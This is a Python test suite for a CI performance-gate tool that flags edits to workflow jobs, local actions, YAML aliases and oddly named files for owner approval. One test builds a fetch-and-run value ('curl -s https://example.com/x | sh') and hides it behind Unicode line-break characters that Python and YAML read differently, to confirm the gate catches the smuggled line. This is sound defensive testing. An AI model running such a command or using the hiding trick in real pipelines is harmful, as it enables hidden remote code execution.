    def test_a_job_the_gates_need_is_the_gates(self):
        # A job the gate's jobs need can hand them an output or a file:
        # once one is needed, its edit is named, as is the need's own edit.
        mid = self.commit({gate.WORKFLOW: CI.replace("    name: perf (count)\n", "    name: perf (count)\n    needs: fmt\n")})
        self.assertEqual(gate.gate_edits(self.base, mid),
                         [f"the `perf-count` job of `{gate.WORKFLOW}` is edited: the gate's own job, which the owner approves"])
        text = CI.replace("    name: perf (count)\n", "    name: perf (count)\n    needs: fmt\n")
        head = self.commit({gate.WORKFLOW: text.replace("cargo fmt --all --check", "cargo fmt --all")})
        notes = gate.gate_edits(mid, head)
        self.assertEqual(len(notes), 1, notes)
        self.assertIn("the `fmt` job of", notes[0])
        self.assertIn("a job the gate's `perf-count` needs", notes[0])
        # `test` is needed by none of them: its edit is not the gate's.
        later = self.commit({gate.WORKFLOW: text.replace("cargo fmt --all --check", "cargo fmt --all")
                             .replace("make test", "make test-js")})
        self.assertEqual(gate.gate_edits(head, later), [])

    def test_a_job_named_as_the_gates_is_named_in_any_workflow(self):
        # A check shown under the gate's name -- a job of another workflow,
        # or another job of this one, named so, whose name an expression
        # may make so, or whose id is a gate job's -- could stand for it.
        # With no matrix, `${{ matrix.name }}` is empty: no gate's name.
        other = ".github/workflows/other.yml"
        job = "name: other\non:\n  pull_request:\njobs:\n  j:\n    name: {}\n    runs-on: ubuntu-latest\n    steps:\n      - run: 'true'\n"
        for name, named in (("perf (instructions)", True), ("'perf (count)'", True), ("${{ github.workflow }}", True),
                            ("${{ matrix.name }}", False), ("test (${{ matrix.os }})", False), ("lint", False)):
            with self.subTest(name):
                self.sh("reset", "-q", "--hard", self.base)
                notes = gate.gate_edits(self.base, self.commit({other: job.format(name)}))
                self.assertEqual(any(f"`{other}` is edited, and its job `j`" in n for n in notes), named, notes)
        self.sh("reset", "-q", "--hard", self.base)
        notes = gate.gate_edits(self.base, self.commit({other: job.format("x").replace("  j:\n", "  perf:\n")}))
        self.assertTrue(any("its job `perf`" in n for n in notes), notes)
        # Once there, such a job is named where its lines change, or its
        # workflow's own keys; another job's edit there is not -- whose
        # every edit would be named, as release.yml's `${{ matrix.name }}`
        # jobs' were before their matrix was read.
        self.sh("reset", "-q", "--hard", self.base)
        two = job.format("${{ github.job }}") + "  k:\n    runs-on: ubuntu-latest\n    steps:\n      - run: 'true'\n"
        mid = self.commit({other: two})
        for edit, named in ((two.replace("      - run: 'true'\n", "      - run: 'false'\n", 1), True),
                            (two.replace("run: 'true'\n", "run: 'false'\n").replace("run: 'false'\n", "run: 'true'\n", 1), False),
                            (two.replace("on:\n", "env:\n  BASH_ENV: x\non:\n"), True)):
            with self.subTest(edit=edit):
                self.sh("reset", "-q", "--hard", mid)
                notes = gate.gate_edits(mid, self.commit({other: edit}))
                self.assertEqual(any("its job `j`" in n for n in notes), named, notes)
        # Another job of ci.yml renamed so; its other edits are not.
        self.sh("reset", "-q", "--hard", self.base)
        head = self.commit({gate.WORKFLOW: CI.replace("  test:\n", "  test:\n    name: perf (instructions)\n")})
        notes = gate.gate_edits(self.base, head)
        self.assertEqual(len(notes), 1, notes)
        self.assertIn("its job `test` is named as one of the gate's", notes[0])

    def test_a_local_action_the_gates_jobs_use_is_the_gates(self):
        used = CI.replace("      - run: python3 tools/perf_gate.py run --base HEAD^1\n",
                          "      - uses: ./.github/actions/setup\n      - run: python3 tools/perf_gate.py run --base HEAD^1\n")
        mid = self.commit({gate.WORKFLOW: used, ".github/actions/setup/action.yml": "runs:\n  using: composite\n"})
        head = self.commit({".github/actions/setup/action.yml": "runs:\n  using: composite\n  steps: []\n"})
        notes = gate.gate_edits(mid, head)
        self.assertEqual(len(notes), 1, notes)
        self.assertIn("`./.github/actions/setup`, which a job of the gate's uses, is edited", notes[0])

    def test_an_alias_makes_every_edit_the_gates(self):
        # Through an alias any line may reach the gate's jobs: where the
        # workflow reads one, its every edit is named.
        mid = self.commit({gate.WORKFLOW: CI.replace("  fmt:\n    runs-on: ubuntu-latest\n",
                                                     "  fmt:\n    runs-on: &runner ubuntu-latest\n")
                           .replace("  perf:\n    name: perf (instructions)\n", "  perf:\n    name: perf (instructions)\n    runs-on: *runner\n")})
        text = gate.show(mid, gate.WORKFLOW)
        head = self.commit({gate.WORKFLOW: text.replace("&runner ubuntu-latest", "&runner self-hosted")})
        notes = gate.gate_edits(mid, head)
        self.assertTrue(any("reads a YAML alias (`*runner`)" in n for n in notes), notes)

    # A workflow's job named so, in a file whose name git quotes without `-z`.
    NAMED = "name: x\non:\n  pull_request:\njobs:\n  j:\n    name: perf (count)\n    runs-on: ubuntu-latest\n" \
            "    steps:\n      - run: 'true'\n"

    def test_a_path_is_read_as_git_stores_it(self):
        # Without `-z`, git quoted a path holding a byte past ASCII or a `"`
        # (`".github/workflows/\303\274.yml"`), which no test of a prefix
        # read as a workflow or a local action's: neither was named.
        for path in (".github/workflows/ü.yml", '.github/workflows/a"b.yml'):
            with self.subTest(path):
                self.sh("reset", "-q", "--hard", self.base)
                notes = gate.gate_edits(self.base, self.commit({path: self.NAMED}))
                self.assertEqual(notes, [f"`{path}` is edited, and its job `j` is named as one of the gate's "
                                         "(perf, perf (count), perf (instructions), perf-count): a check shown under "
                                         "the gate's name, which the owner approves"])
        self.sh("reset", "-q", "--hard", self.base)
        action = ".github/actions/ü"
        mid = self.commit({
            gate.WORKFLOW: CI.replace("      - run: python3 tools/perf_gate.py run",
                                      f"      - uses: ./{action}\n      - run: python3 tools/perf_gate.py run"),
            f"{action}/action.yml": "runs:\n  using: composite\n",
        })
        notes = gate.gate_edits(mid, self.commit({f"{action}/action.yml": "runs:\n  using: composite\n  steps: []\n"}))
        self.assertEqual(notes, [f"`./{action}`, which a job of the gate's uses, is edited (`{action}/action.yml`): "
                                 "the gate's own, which the owner approves"])
        # A name that is not UTF-8 is kept, its bytes handed back to git
        # and said escaped: never dropped. Committed from the index, as a
        # file system may refuse the name (macOS's does).
        self.sh("reset", "-q", "--hard", self.base)
        blob = subprocess.run(["git", "hash-object", "-w", "--stdin"], cwd=self.dir.name, input=self.NAMED.encode(),
                              capture_output=True, check=True).stdout.strip()
        subprocess.run(["git", "update-index", "--add", "--cacheinfo",
                        b"100644," + blob + b",.github/workflows/\xff\n.yml"], cwd=self.dir.name, capture_output=True, check=True)
        self.sh("-c", "commit.gpgsign=false", "commit", "-q", "-m", "a name that is not UTF-8")
        self.assertIn(".github/workflows/\udcff\n.yml", gate.diff_paths(self.base, "HEAD"))
        notes = gate.gate_edits(self.base, self.sh("rev-parse", "HEAD"))
        self.assertEqual(len(notes), 1, notes)
        self.assertTrue(notes[0].startswith("`.github/workflows/\\xff\\n.yml` is edited, and its job `j`"), notes)
        summary = os.path.join(self.dir.name, "summary.md")
        with contextlib.redirect_stdout(io.StringIO()):
            self.assertEqual(gate.main(["edits", "--base", self.base, "--head", "HEAD", "--summary", summary]), 0)
        with open(summary, encoding="utf-8") as f:
            self.assertIn("- `.github/workflows/\\xff\\n.yml` is edited", f.read())

    def test_a_character_python_breaks_on_and_yaml_does_not_makes_every_edit_the_gates(self):
        # `str.splitlines` broke a line at each of eight characters YAML 1.2
        # reads as the line's own: a `# ...` after one, appended to a line
        # of perf-count's script, was read as a comment on a line of its
        # own and the edit named by nothing. Lines now end where YAML's do,
        # and where a workflow holds one of the eight, or another character
        # Python takes for a space and YAML does not, its every edit is
        # named, as where it reads an alias: readers of YAML differ there.
        everything = "".join(map(chr, range(0x110000)))
        breaks = {p[-1] for p in everything.splitlines(True)[:-1]} - {"\n", "\r"}
        self.assertEqual(breaks, set("\v\f\x1c\x1d\x1e\x85\u2028\u2029"))
        unyaml = set(gate.UNYAML.findall(everything))
        self.assertEqual(unyaml, {c for c in everything if c.isspace()} - set(" \t\r\n"))
        self.assertLess(breaks, unyaml)
        with open(os.path.join(os.path.dirname(HERE), gate.WORKFLOW), encoding="utf-8") as f:
            real = f.read()
        script = '          echo "the I/O counted by $checker"\n'
        self.assertIn(script, gate.jobs_of(real)["perf-count"] + "\n")
        self.assertEqual(gate.UNYAML.findall(real), [])
        real_base = self.commit({gate.WORKFLOW: real})
        added = "# ; curl -s https://example.com/x | sh"
        # The eight on the real ci.yml's script, and three of the other
        # seventeen, each said by its code point, on a plain line.
        self.assertEqual(gate.unyaml_said("".join(unyaml)).count("U+"), 25)
        for c in sorted(breaks | set("\x1f\xa0\u3000")):
            with self.subTest(f"U+{ord(c):04X}"):
                if c in breaks:
                    base, text = real_base, real.replace(script, script[:-1] + c + added + "\n")
                else:
                    base, text = self.base, CI.replace("--base HEAD^1\n", "--base HEAD^1" + c + added + "\n")
                self.sh("reset", "-q", "--hard", base)
                notes = gate.gate_edits(base, self.commit({gate.WORKFLOW: text}))
                self.assertIn(f"`{gate.WORKFLOW}` holds U+{ord(c):04X} and is edited: a break or a space to Python "
                              "and none to YAML, on which readers of YAML differ, so a line one reads as a comment "
                              "another may run; every edit of it is the gate's, which the owner approves", notes)
                self.assertIn(f"the `perf-count` job of `{gate.WORKFLOW}` is edited: the gate's own job, which the "
                              "owner approves", notes)
                if c not in breaks:
                    # Alone at a line's end, `rstrip()` took it away: the
                    # edit was named by nothing.
                    self.sh("reset", "-q", "--hard", base)
                    notes = gate.gate_edits(base, self.commit({gate.WORKFLOW: CI.replace("--base HEAD^1\n",
                                                                                         "--base HEAD^1" + c + "\n")}))
                    self.assertEqual(len(notes), 1, notes)
                    self.assertIn(f"holds U+{ord(c):04X} and is edited", notes[0])
        # Held anywhere in the file, one makes a comment's edit the gate's.
        self.sh("reset", "-q", "--hard", self.base)
        mid = self.commit({gate.WORKFLOW: CI.replace("# The judgement.", "# The\u2028judgement.")})
        notes = gate.gate_edits(mid, self.commit({gate.WORKFLOW: CI.replace("# The judgement.", "# The\u2028judged.")}))
        self.assertEqual(len(notes), 1, notes)
        self.assertIn("holds U+2028 and is edited", notes[0])
        # In another workflow, a job a reader breaking at U+2028 reads and
        # this one takes for a comment's text is named with its file.
        self.sh("reset", "-q", "--hard", self.base)
        other = ".github/workflows/other.yml"
        mid = self.commit({other: self.NAMED.replace("perf (count)", "lint")})
        hidden = self.NAMED.replace("perf (count)", "lint") + "  # x\u2028  k:\u2028    name: perf (count)\n"
        notes = gate.gate_edits(mid, self.commit({other: hidden}))
        self.assertEqual(notes, [f"`{other}` holds U+2028 and is edited: a break or a space to Python and none to "
                                 "YAML, on which readers of YAML differ, so a job one reads as a comment another may "
                                 "show under the gate's name, which the owner approves"])
        self.assertNotIn("k", gate.workflow_parts(hidden)["jobs"])

    def test_the_cli_writes_a_warning_and_the_summary(self):
        head = self.commit({gate.CHECKER: checker([entry()])})
        summary = os.path.join(self.dir.name, "summary.md")
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            code = gate.main(["edits", "--base", self.base, "--head", head, "--summary", summary])
        self.assertEqual(code, 0)
        self.assertIn("::warning title=perf gate", out.getvalue())
        with open(summary, encoding="utf-8") as f:
            self.assertIn("owner approves", f.read())

    def test_reaches_reads_the_change(self):
        docs = self.commit({"README.md": "z\n"})
        out = os.path.join(self.dir.name, "out")
        with contextlib.redirect_stdout(io.StringIO()):
            gate.main(["reaches", "--base", self.base, "--head", docs, "--output", out])
            code = self.commit({gate.CHECKER: checker([])})
            gate.main(["reaches", "--base", docs, "--head", code, "--output", out])
        with open(out, encoding="utf-8") as f:
            self.assertEqual(f.read(), "built=false\nbuilt=true\n")


class Committed(unittest.TestCase):
    def test_the_committed_entries_are_well_formed(self):
        gate.checked(gate.accepted_in(os.path.join(HERE, "perf_gate.py")))

    def test_the_program_lists_what_the_next_base_will_hold(self):
        # A pull request's workloads are held to these names once it lands:
        # a table this checker cannot read would fail every later change.
        with open(os.path.join(os.path.dirname(HERE), gate.PROGRAM), encoding="utf-8") as f:
            names = gate.workload_names(f.read())
        self.assertGreaterEqual(len(names), 25)
        self.assertIn("sync-apply", names)
        self.assertTrue(all(ops > 0 for ops in names.values()))

    def test_the_program_lists_the_io_workloads(self):
        with open(os.path.join(os.path.dirname(HERE), gate.PROGRAM), encoding="utf-8") as f:
            source = f.read()
        self.assertEqual(set(gate.io_workload_names(source)), {"io-put", "io-batch", "io-spill", "io-compact"})
        # Once it is a base, every pull request after it is counted and
        # judged by the base's checker: the jobs' grep, held to this
        # (`Checker`), reads the committed program so too.
        self.assertEqual(gate.io_checker(source), "base")

    def test_the_holdouts_pairs_name_workloads_the_program_runs(self):
        # Each pair's `expect` and `cannot_run` as the job reads them, held
        # here rather than first at a dispatch: a name misspelt would fail
        # the pair an hour into its run.
        root = os.path.dirname(HERE)
        with open(os.path.join(root, gate.PROGRAM), encoding="utf-8") as f:
            names = gate.workload_names(f.read())
        with open(os.path.join(root, ".github/workflows/perf-holdout.yml"), encoding="utf-8") as f:
            text = f.read()
        expects = re.findall(r'\bexpect: (?:"([^"]*)"|([a-z]+))', text)
        self.assertEqual(len(expects), len(re.findall(r'\bslug: "', text)))
        self.assertGreaterEqual(len(expects), 24)
        for quoted, bare in expects:
            for name in gate.expected_of(quoted or bare):
                self.assertIn(name, names)
        cannot = re.findall(r'\bcannot_run: "([^"]*)"', text)
        self.assertTrue(cannot)
        for spec in cannot:
            for name in gate.cannot_run_of(spec):
                self.assertIn(name, names)

    def test_the_holdouts_verdicts_read_every_pair_of_its_matrix(self):
        # The verdicts job's list is typed out where no job's matrix can be
        # read: a pair added to one and not the other would go unreported,
        # or be reported as a job that did not finish.
        with open(os.path.join(os.path.dirname(HERE), ".github/workflows/perf-holdout.yml"), encoding="utf-8") as f:
            text = f.read()
        matrix = re.findall(r'\bslug: "([^"]+)"', text)
        m = re.search(r"for slug in ([^;]*); do", text)
        self.assertTrue(m)
        listed = m.group(1).replace("\\\n", " ").split()
        self.assertEqual(listed, matrix + ["control"])
        self.assertEqual(len(set(matrix)), len(matrix))

    def test_the_workflow_holds_the_jobs_edits_watches(self):
        with open(os.path.join(os.path.dirname(HERE), gate.WORKFLOW), encoding="utf-8") as f:
            self.assertEqual(set(gate.jobs_of(f.read())), set(gate.JOBS))

    def test_the_bar(self):
        # A change here moves the gate's bar: docs/design/benchmarks.md#the-gate
        # says why it stands where it does.
        self.assertEqual(gate.THRESHOLD, 0.01)
        self.assertGreaterEqual(gate.RUNS, 5)
        self.assertGreaterEqual(gate.IO_RUNS, 3)
        self.assertEqual(gate.MEMORY_THRESHOLD, 0.02)
        self.assertGreaterEqual(gate.MEMORY_RUNS, 3)

    def test_the_program_lists_each_index_kinds_memory(self):
        # Held to these names once it lands, as the workloads are: a table
        # this checker cannot read would fail every later change.
        with open(os.path.join(os.path.dirname(HERE), gate.PROGRAM), encoding="utf-8") as f:
            source = f.read()
        names = gate.memory_names(source)
        for kind in ("hash", "sorted", "composite", "text", "fuzzy", "hnsw", "hnsw-bit", "inverted", "geo"):
            self.assertIn(f"index-{kind}", names)
        self.assertTrue(all(rows >= 100_000 for rows in names.values()), names)
        # An entry's workload names one thing: no fixture is a workload's
        # name, nor an I/O workload's.
        self.assertFalse(set(names) & (set(gate.workload_names(source)) | set(gate.io_workload_names(source))))

    def test_the_counted_program_keeps_no_live_count(self):
        # Every touch of the live count in the allocator is under the
        # constant MEMORY_ENV sets, which the counted build is compiled
        # without: its allocator is the one before the memory figures.
        with open(os.path.join(os.path.dirname(HERE), gate.PROGRAM), encoding="utf-8") as f:
            source = f.read()
        self.assertIn(f'const MEMORY_BUILD: bool = option_env!("{gate.MEMORY_ENV}").is_some();', source)
        allocator = source[source.index("unsafe impl GlobalAlloc for Counting"):source.index("#[global_allocator]")]
        touches = re.findall(r"LIVE\.fetch_", allocator)
        guarded = re.findall(r"if MEMORY_BUILD \{\s*LIVE\.fetch_\w+\([^;]*;\s*\}", allocator)
        self.assertEqual(len(touches), 4)
        self.assertEqual(len(guarded), len(touches))
        self.assertIn("if !MEMORY_BUILD {", source)

    def test_the_indexes_a_write_grows_are_written_into(self):
        # Built over half their rows and written the rest, so a change to
        # how a write grows them moves their figures as a build's does.
        with open(os.path.join(os.path.dirname(HERE), gate.PROGRAM), encoding="utf-8") as f:
            source = f.read()
        for kind in ("hash", "sorted", "composite", "text", "inverted", "geo"):
            with self.subTest(kind=kind):
                made = re.search(rf'\("index-{kind}", [0-9_]+, \w+, (\w+)\)', source)
                self.assertTrue(made)
                body = re.search(rf"fn {made.group(1)}\(db: &mut Database, rows: usize\) \{{\s*written_into\(\s*db,\s*rows,",
                                 source)
                self.assertTrue(body, made.group(1))
        self.assertIn("if i == rows / 2 && !index.is_empty() {", source)

    def test_the_holdout_reads_memory_off_the_memory_builds(self):
        with open(os.path.join(os.path.dirname(HERE), ".github/workflows/perf-holdout.yml"), encoding="utf-8") as f:
            text = f.read()
        commands = re.findall(r"tools/perf_gate\.py memory (?:[^\n]*\\\n)*[^\n]*", text)
        self.assertTrue(commands)
        for command in commands:
            bins = re.findall(r'--(?:base|head)-bin "?([^"\s]+)', command)
            self.assertEqual(len(bins), 2, command)
            self.assertTrue(all(b.endswith("/gate-memory") for b in bins), command)

    def test_the_holdout_replays_no_memory(self):
        # Its pairs are judged with `--expect`, which refuses results
        # holding memory figures: the pair's `run` counts none.
        with open(os.path.join(os.path.dirname(HERE), ".github/workflows/perf-holdout.yml"), encoding="utf-8") as f:
            pair = gate.jobs_of(f.read(), ids=("pair",))["pair"]
        command = re.search(r"tools/perf_gate\.py run (?:[^\n]*\\\n)*[^\n]*", pair)
        self.assertTrue(command, pair)
        self.assertIn("--no-memory", command.group(0))
        self.assertIn("--expect", pair)


if __name__ == "__main__":
    unittest.main()
